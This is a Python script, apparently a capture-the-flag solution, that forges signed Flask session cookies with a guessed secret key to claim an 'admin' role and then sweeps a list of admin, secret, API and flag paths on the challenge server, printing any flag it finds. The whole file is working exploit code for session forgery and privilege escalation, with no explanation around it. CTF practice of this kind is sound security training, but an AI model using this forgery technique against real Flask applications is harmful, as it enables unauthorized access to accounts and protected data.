#!/usr/bin/env python3
import sys, urllib.request, urllib.error
from flask import Flask
from flask.sessions import SecureCookieSessionInterface

BASE = "http://challenge.tcshackquest.com:36417"

def forge(payload, secret="papamama"):
    app = Flask(__name__)
    app.secret_key = secret
    s = SecureCookieSessionInterface().get_signing_serializer(app)
    return s.dumps(payload)

def get(path, cookie=None):
    req = urllib.request.Request(BASE + path, headers={"Cookie": f"session={cookie}"} if cookie else {})
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read(), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read(), dict(e.headers)

paths = ["/", "/admin", "/admin/", "/admin/secrets", "/admin/dashboard", "/admin/panel",
         "/admin/users", "/admin/tasks", "/admin/info", "/admin/actions", "/admin/flag",
         "/secrets", "/secret", "/dashboard", "/tasks", "/task", "/flag", "/flag.txt",
         "/login", "/register", "/api", "/api/flag", "/api/secrets", "/profile", "/settings",
         "/home", "/user", "/users", "/account", "/me", "/session", "/cookie"]

for label, payload in [
    ("admin", {"user_id":1,"username":"camy-anderson","role":"admin"}),
    ("user",  {"user_id":1,"username":"camy-anderson","role":"user"}),
]:
    c = forge(payload)
    print(f"### role={label} cookie={c}")
    for p in paths:
        st, body, hdrs = get(p, c)
        ct = hdrs.get("Content-Type","")
        extra = ""
        if b"HQ11{" in body:
            extra = "  <<< FLAG " + body[body.index(b"HQ11{"):body.index(b"HQ11{")+80].decode("utf-8","replace")
        print(f"{st:3} {p:20} {len(body):6} {ct[:30]}{extra}")
    print()
